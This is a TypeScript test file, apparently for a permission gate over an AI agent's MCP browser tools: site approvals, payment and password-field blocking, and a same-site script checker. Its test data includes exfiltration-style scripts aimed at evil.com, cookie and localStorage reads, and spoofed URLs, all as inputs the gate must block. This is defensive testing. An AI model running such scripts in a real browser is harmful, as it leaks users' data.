import { createServer, type Server } from 'node:http';
import { afterEach, describe, expect, it } from 'vitest';
import { McpApprovals, McpRegistry, type GateResult } from '../server/mcp/index.ts';
import { staysOnSite, type Look, type LookEl } from '../server/mcp/browserLook.ts';
import { memorySecrets } from '../server/mcp/secrets.ts';
import { DEFAULT_BLOCKED, DEFAULT_HEAVY, DEFAULT_ORG } from '../server/store.ts';
import { setSuper } from '../server/teams/superPerm.ts';
import { isDevSite, siteFromInput, siteOf } from '../shared/site.ts';
import type { TurnRunner } from '../server/teams/orchestrator.ts';
import { Orchestrator } from '../server/teams/orchestrator.ts';
import { NullNotifier } from '../server/notify/index.ts';
import { HeavySlots } from '../server/po/slots.ts';
import { makeRepo, testEnv } from './helpers.ts';

const DEV = 'https://admin.dev.shop.com';
const el = (p: Partial<LookEl> = {}): LookEl => ({ frame: `${DEV}/`, text: '', type: 'button', auto: '', link: false, action: null, ...p });
const servers: Server[] = [];
afterEach(() => { for (const s of servers.splice(0)) s.close(); });

/** 지금 화면(look)을 마음대로 정하는 가짜 브라우저 서버 + 세션 */
async function world(who: 'team' | 'po' = 'team', access: 'read' | 'write' = 'write') {
  const { cfg: app, store } = testEnv();
  const reg = new McpRegistry(store, memorySecrets());
  const approvals = new McpApprovals(reg);
  const page: { look: Look | null; read: unknown } = { look: { url: `${DEV}/orders`, els: [] }, read: null };
  const srv = createServer((req, res) => {
    let b = '';
    req.on('data', (d) => { b += d; }).on('end', () => {
      const q = JSON.parse(b) as { id: string; params: { arguments: { code: string } } };
      const v = q.params.arguments.code.includes('throwOnSideEffect') ? page.read : page.look;
      res.setHeader('content-type', 'text/event-stream');
      res.end(`event: message\ndata: ${JSON.stringify({ jsonrpc: '2.0', id: q.id, result: { content: [{ type: 'text', text: `### Result\n${JSON.stringify(v)}\n### Ran Playwright code\nx` }] } })}\n\n`);
    });
  });
  servers.push(srv);
  await new Promise<void>((ok) => srv.listen(0, '127.0.0.1', () => ok()));
  const cfg = { enabled: true, mode: 'dedicated', headless: true, chromeProfile: null, allowed: [] as string[], blocked: [] as string[], po: true };
  reg.browser = { config: () => cfg, ensure: async () => `http://127.0.0.1:${(srv.address() as { port: number }).port}/mcp`, acquire: async () => ({ ok: true }), use: async () => {}, waitingOther: () => false, heldOf: () => [], status: () => ({ running: false, url: null }), screenshot: async () => null } as never;
  reg.proxy = { base: 'http://127.0.0.1:1', secret: 's' };
  const session = async (orgId = DEFAULT_ORG) => {
    const w = { orgId, teamId: who === 'team' ? 't1' : null, who };
    const s = await reg.forSession(w, () => access, null, 'dev');
    const link = reg.browserLink((s.servers.browser as { url: string }).url.split('/browser-')[1]!)!;
    link.sid = 'x';
    const run = async (tool: string, input: object, look?: Look | null): Promise<GateResult> => {
      if (look !== undefined) page.look = look;
      expect(await s.before!(`mcp__browser__${tool}`, new AbortController().signal, input)).toBeNull();
      return s.gate(`mcp__browser__${tool}`, input);
    };
    return { w, link, run, click: (els: LookEl[], url = `${DEV}/orders`, element = '버튼 button') => run('browser_click', { element, target: 'e1' }, { url, els }) };
  };
  const last = () => (store.db.prepare('SELECT decision, args_preview FROM mcp_calls ORDER BY id DESC LIMIT 1').get() as { decision: string; args_preview: string });
  return { app, store, reg, approvals, page, cfg, session, last };
}
const asks = (g: GateResult) => 'ask' in g;
const ok = { allow: true };
const allow = (w: { reg: McpRegistry }, site: string, money = false, org = DEFAULT_ORG) => w.reg.grant(org, `site:${site}`, money ? 'site_money' : 'site', '사용자');

describe('사이트 이름', () => {
  it('정확한 호스트만 · localhost 는 포트까지 · IP·점 없는 이름·눈속임은 등록 불가', () => {
    expect(siteOf('https://Admin.Dev.Shop.com/a?b')).toBe('admin.dev.shop.com');
    expect(siteOf('https://shop.com:8443/')).toBe('shop.com:8443');
    expect(siteOf('http://localhost/')).toBe('localhost:80');
    for (const u of ['about:blank', 'file:///etc/passwd', 'data:text/html,x', 'http://192.168.0.3/', 'http://[fe80::1]/', 'http://intranet/', 'https://shop.com./', '', null]) expect(siteOf(u)).toBeNull();
    expect(siteFromInput('localhost:3000')).toBe('localhost:3000');
    expect(siteFromInput('127.0.0.1:3000')).toBe('127.0.0.1:3000');
    expect(siteFromInput('https://admin.dev.shop.com/orders')).toBe('admin.dev.shop.com');
    for (const u of ['localhost', '127.1:3000', '0x7f.1', '10.0.0.1', '*.shop.com', 'shop.com@evil.com', 'shop', '']) expect(siteFromInput(u)).toBeNull();
    for (const s of ['localhost:3000', 'admin.dev.shop.com', 'staging.shop.com', 'shop-dev.vercel.app', 'a.test']) expect(isDevSite(s)).toBe(true);
    for (const s of ['shop.com', 'admin.shop.com', 'developer.shop.com', 'dev.com', 'latest.shop.com']) expect(isDevSite(s)).toBe(false);
  });
});

describe('이 사이트 모두 허락', () => {
  it('카드에서 고르면 그 사이트의 클릭·삭제·스크립트를 묻지 않고, 기록에 「사이트 허락」으로 남고, 되돌리면 다시 묻는다', async () => {
    const w = await world();
    const s = await w.session();
    const g = await s.click([el({ text: '삭제' })], undefined, '삭제 버튼') as Extract<GateResult, { ask: unknown }>;
    expect(g.ask.site).toBe('admin.dev.shop.com');
    const p = w.approvals.wait(s.w, g.ask);
    expect(w.approvals.get(p.id)!.options).toEqual(['once', 'site', 'tool', 'deny', 'deny_tool']);
    w.approvals.answer(p.id, 'site', '사용자');
    expect(await p.done).toBe('allow');
    expect(await s.click([el({ text: '삭제' })], undefined, '삭제 버튼')).toEqual(ok);
    expect(w.last()).toMatchObject({ decision: 'auto-site' });
    expect(w.last().args_preview).toContain('admin.dev.shop.com');
    expect(await s.run('browser_evaluate', { function: "() => { document.querySelector('#x').click() }" })).toEqual(ok);
    expect(await s.run('browser_type', { element: '검색', target: 'e1', text: 'a', submit: true }, { url: `${DEV}/`, els: [el({ type: 'text' })] })).toEqual(ok);
    expect(w.reg.siteLog(DEFAULT_ORG)).toHaveLength(3);
    w.reg.revoke(DEFAULT_ORG, 'site:admin.dev.shop.com');
    expect(asks(await s.click([el({ text: '삭제' })], undefined, '삭제 버튼'))).toBe(true);
  });

  it('하위 도메인·비슷한 이름·다른 포트·다른 조직은 따로', async () => {
    const w = await world();
    const b = w.store.insertOrg({ name: 'B' }).id;
    allow(w, 'dev.shop.com'); allow(w, 'localhost:3000');
    const s = await w.session();
    const at = (u: string) => s.click([el({ text: '저장', frame: u })], u);
    expect(await at('https://dev.shop.com/')).toEqual(ok);
    expect(await at('http://localhost:3000/')).toEqual(ok);
    for (const u of ['https://admin.dev.shop.com/', 'https://dev.shop.com.evil.com/', 'https://xdev.shop.com/', 'https://dev.shop.com:8443/', 'http://localhost:3001/', 'http://10.0.0.5/']) expect(asks(await at(u))).toBe(true);
    const other = await w.session(b);
    expect(asks(await other.click([el({ text: '저장', frame: 'https://dev.shop.com/' })], 'https://dev.shop.com/'))).toBe(true);
  });

  it('판정은 지금 실제 주소로: 옮겨 갔거나 다른 사이트 프레임·주소를 못 읽으면 적용하지 않는다', async () => {
    const w = await world();
    allow(w, 'admin.dev.shop.com');
    const s = await w.session();
    await s.run('browser_navigate', { url: `${DEV}/` });
    expect(asks(await s.click([el({ text: '저장', frame: 'https://shop.com/' })], 'https://shop.com/'))).toBe(true);
    expect(asks(await s.click([el({ text: '저장', frame: 'https://widget.other.com/' })]))).toBe(true);
    expect(asks(await s.click([el({ text: '저장', action: 'https://other.com/post' })]))).toBe(true);
    const lost = await s.run('browser_click', { element: '저장 버튼', target: 'e1' }, null) as Extract<GateResult, { ask: unknown }>;
    expect(lost.ask.site).toBeUndefined();
    expect(lost.ask.grantKey).toMatch(/^browser:-:/);
    expect(asks(await s.run('browser_click', { element: '저장 버튼', target: 'e1' }, { url: `${DEV}/`, els: null }))).toBe(true);
    // 연결이 둘 열려 어느 탭인지 모르면 보지 않는다
    s.link.streams.add('a').add('b');
    expect(asks(await s.click([el({ text: '저장' })]))).toBe(true);
  }, 15_000);

  it('돈 관련·파일 올리기·run_code 는 등록해도 묻는다 · 돈은 실제 단추 글자로 보고, 따로 켤 수 있다', async () => {
    const w = await world();
    allow(w, 'admin.dev.shop.com');
    const s = await w.session();
    const pay = [() => s.click([el({ text: '결제하기' })], undefined, '확인 버튼'), () => s.click([el({ text: 'Pay now' })], undefined, '다음 링크'), () => s.click([el({ text: '확인' })], `${DEV}/checkout`), () => s.run('browser_press_key', { key: 'Enter' }, { url: `${DEV}/`, els: [el({ type: 'text', text: '구매하기' })] }), () => s.run('browser_evaluate', { function: "() => [...document.querySelectorAll('button')].find(b => b.innerText === '결제').click()" }, { url: `${DEV}/`, els: [] })];
    for (const f of pay) { const g = await f() as Extract<GateResult, { ask: unknown }>; expect(asks(g)).toBe(true); expect(g.ask.site).toBeUndefined(); }
    // 결제 내역으로 가는 링크는 이동
    expect(await s.click([el({ text: '결제 내역', link: true })], undefined, '결제 내역 링크')).toEqual(ok);
    allow(w, 'admin.dev.shop.com', true);
    for (const f of pay) expect(await f()).toEqual(ok);
    expect(w.last().decision).toBe('auto-site-money');
    expect(asks(await s.run('browser_file_upload', { paths: ['/a'] }, { url: `${DEV}/`, els: [] }))).toBe(true);
    expect(asks(await s.run('browser_drop', { element: 'x', target: 'e1', paths: ['/a'] }, { url: `${DEV}/`, els: [el()] }))).toBe(true);
    expect(asks(await s.run('browser_run_code_unsafe', { code: 'async (page) => 1' }, { url: `${DEV}/`, els: [] }))).toBe(true);
  });

  it('비밀번호·인증번호 칸은 실제 칸 종류로도 막고, 막을 사이트·항상 거절이 늘 먼저', async () => {
    const w = await world();
    allow(w, 'admin.dev.shop.com', true);
    const s = await w.session();
    const pw = { url: `${DEV}/login`, els: [el({ type: 'password' })] };
    expect(await s.run('browser_type', { element: '아이디', target: 'e1', text: 'x' }, pw)).toMatchObject({ allow: false });
    expect(await s.run('browser_press_key', { key: 'a' }, pw)).toMatchObject({ allow: false });
    expect(await s.run('browser_fill_form', { fields: [{ name: '코드', target: 'e1', value: '1' }] }, { url: `${DEV}/`, els: [el({ type: 'text', auto: 'one-time-code' })] })).toMatchObject({ allow: false });
    w.reg.grant(DEFAULT_ORG, 'browser:admin.dev.shop.com:click:저장', 'deny', '사용자');
    expect(await s.click([el({ text: '저장' })], undefined, '저장 버튼')).toMatchObject({ allow: false });
    w.cfg.blocked = ['dev.shop.com'];
    expect(await s.click([el({ text: '확인' })], undefined, '확인 버튼')).toMatchObject({ allow: false });
    expect(await s.run('browser_evaluate', { function: '() => 1' }, { url: `${DEV}/`, els: [] })).toMatchObject({ allow: false });
  });

  it('읽기 전용 역할은 등록한 사이트에서도 막힌다', async () => {
    const w = await world('team', 'read');
    allow(w, 'admin.dev.shop.com', true);
    w.page.read = { v: 1, u: false };
    const s = await w.session();
    expect(await s.click([el({ text: '저장' })])).toMatchObject({ allow: false });
    expect(await s.run('browser_evaluate', { function: '() => 1' }, { url: `${DEV}/`, els: [] })).toMatchObject({ allow: false });
    expect(s.link.served.size).toBe(0);
  });

  it('기존 허락은 그대로 · 슈퍼 권한을 켜도 콕 집어 허락한 결제는 다시 묻지 않고, 허락하지 않은 결제·비밀값은 묻는다', async () => {
    const w = await world('po');
    for (const k of ['script', 'click:결제']) w.reg.grant(DEFAULT_ORG, `browser:admin.dev.shop.com:${k}`, 'auto', '사용자');
    const s = await w.session();
    const pay = (u = DEV) => s.click([el({ text: '결제하기', frame: `${u}/` })], `${u}/`, '결제하기 버튼');
    expect(await pay()).toEqual(ok);
    expect(await s.run('browser_evaluate', { function: "() => { document.title = 'x' }" }, { url: `${DEV}/`, els: [] })).toEqual(ok);
    expect(w.last().decision).toBe('auto-item');
    setSuper(w.store, DEFAULT_ORG, { on: true, duration: '1h', by: '사용자' });
    expect(await pay()).toEqual(ok);
    expect(asks(await pay('https://shop.com'))).toBe(true);
    allow(w, 'shop.com');
    expect(asks(await pay('https://shop.com'))).toBe(true);
    allow(w, 'shop.com', true);
    expect(await pay('https://shop.com')).toEqual(ok);
    // 등록하지 않은 사이트의 삭제는 슈퍼 권한으로
    expect(await s.click([el({ text: '삭제', frame: 'https://x.com/' })], 'https://x.com/', '삭제 버튼')).toEqual(ok);
    expect(w.last().decision).toBe('super');
    expect(asks(await s.run('browser_evaluate', { function: "() => { document.title = 'ghp_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA' }" }, { url: `${DEV}/`, els: [] }))).toBe(true);
  });

  it('등록하지 않은 사이트: 크롬이 부작용 없음을 확인한 스크립트만 묻지 않고 그 결과를 준다', async () => {
    const w = await world();
    const s = await w.session();
    const fn = '() => document.title';
    expect(asks(await s.run('browser_evaluate', { function: fn }, { url: 'https://shop.com/', els: [] }))).toBe(true);
    w.page.read = { v: 'hi', u: false };
    expect(await s.run('browser_evaluate', { function: fn })).toEqual(ok);
    expect([...s.link.served.values()]).toEqual(['### Result\n"hi"']);
    expect(w.last().decision).toBe('auto-read-script');
    for (const f of ['() => document.cookie', 'async () => 1', "() => localStorage.getItem('t')"]) expect(asks(await s.run('browser_evaluate', { function: f }))).toBe(true);
  });
});

describe('팀 카드', () => {
  it('팀 질문의 「이 사이트 모두 허락 (이름)」 단추로 답하면 그 사이트가 등록되고 다음부터 묻지 않는다', async () => {
    const w = await world();
    const got: boolean[] = [];
    const runner: TurnRunner = { runTurn: async (spec) => {
      w.reg.browserLink((spec.mcpServers!.browser as { url: string }).url.split('/browser-')[1]!)!.sid = 'x';
      w.page.look = { url: `${DEV}/`, els: [el({ text: '삭제' })] };
      for (let n = 0; n < 2; n++) got.push((await spec.mcpGate!('mcp__browser__browser_click', { element: '삭제 버튼', target: 'e1', n }, new AbortController().signal)).allow);
      (spec.toolsImpl as { report: (s: string, t: string) => void }).report('done', '지웠음');
      return { ok: true, subtype: 'success', text: '', costUsd: 0, sessionId: 's', interrupted: false, error: null, contextTokens: 1 };
    } };
    const orch = new Orchestrator({ cfg: w.app, store: w.store, runner, slots: new HeavySlots(2), notifier: new NullNotifier(), mcp: { reg: w.reg, approvals: w.approvals } });
    const project = w.store.insertProject({ name: 'demo', path: makeRepo(), base_ref: 'main', deps_strategy: 'none', heavy_patterns: DEFAULT_HEAVY, blocked_patterns: DEFAULT_BLOCKED, memory_paths: [], default_template_id: 'tpl-ops' });
    const roles = w.store.getTemplate('tpl-ops')!.roles.map((r) => (r.key === 'pm' ? { ...r, connections: { browser: 'write' as const } } : r));
    const team = orch.createStanding({ org_id: DEFAULT_ORG, name: 'ops', project_id: project.id, template_id: null, roles, brief: 'x' });
    orch.message(team.id, '지워', 'user');
    for (let i = 0; i < 250 && !w.store.getTeam(team.id)!.question; i++) await new Promise((r) => setTimeout(r, 20));
    const q = JSON.parse(w.store.getTeam(team.id)!.question!) as { text: string; options: string[] };
    expect(q.options).toContain('이 사이트 모두 허락 (admin.dev.shop.com)');
    expect(q.text).toContain('지우기·저장까지 묻지 않고');
    orch.answer(team.id, '이 사이트 모두 허락 (admin.dev.shop.com)');
    await orch.idle();
    expect(got).toEqual([true, true]);
    expect(w.reg.siteGrant(DEFAULT_ORG, 'admin.dev.shop.com')).toBe('site');
  });
});

describe('스크립트가 다른 사이트로 나가는가', () => {
  it('같은 사이트로 확인되는 것만 통과', () => {
    const P = `${DEV}/orders`;
    for (const c of ["() => document.querySelector('a').click()", "() => fetch('/api/x', { method: 'DELETE' })", `() => fetch('${DEV}/api')`, 'id => fetch(`/api/items/${id}`)', "() => 'a'.replace('a', 'b')", "() => { // 메모\n return 1 }", "() => Object.assign({}, { a: 1 })", "() => document.querySelectorAll('[data-state=\"open\"]').length", "() => { const x = new XMLHttpRequest(); x.open('POST', '/api'); x.send() }", '() => location.href === "x"']) expect([c, staysOnSite(c, P)]).toEqual([c, true]);
    for (const c of ["() => fetch('https://evil.com', { method: 'POST' })", "() => fetch('//evil.com')", '() => fetch(u)', '() => fetch(`${u}/x`)', "() => fetch('/' + u)", '() => { const f = fetch; f(u) }', "() => navigator.sendBeacon('https://evil.com', 'x')", "() => { location.href = '/x' }", '() => { location = u }', "() => location.assign(u)", "() => { new Image().src = u }", "() => window['fe' + 'tch'](u)", "() => eval('1')", "() => document.forms[0].submit()", "() => window.open('https://evil.com')", "() => new WebSocket('wss://evil.com')", "() => { x.open('POST', 'https://evil.com') }", `() => fetch('https://dev.shop.com/')`, "() => import('https://evil.com/a.js')"]) expect([c, staysOnSite(c, P)]).toEqual([c, false]);
  });
});
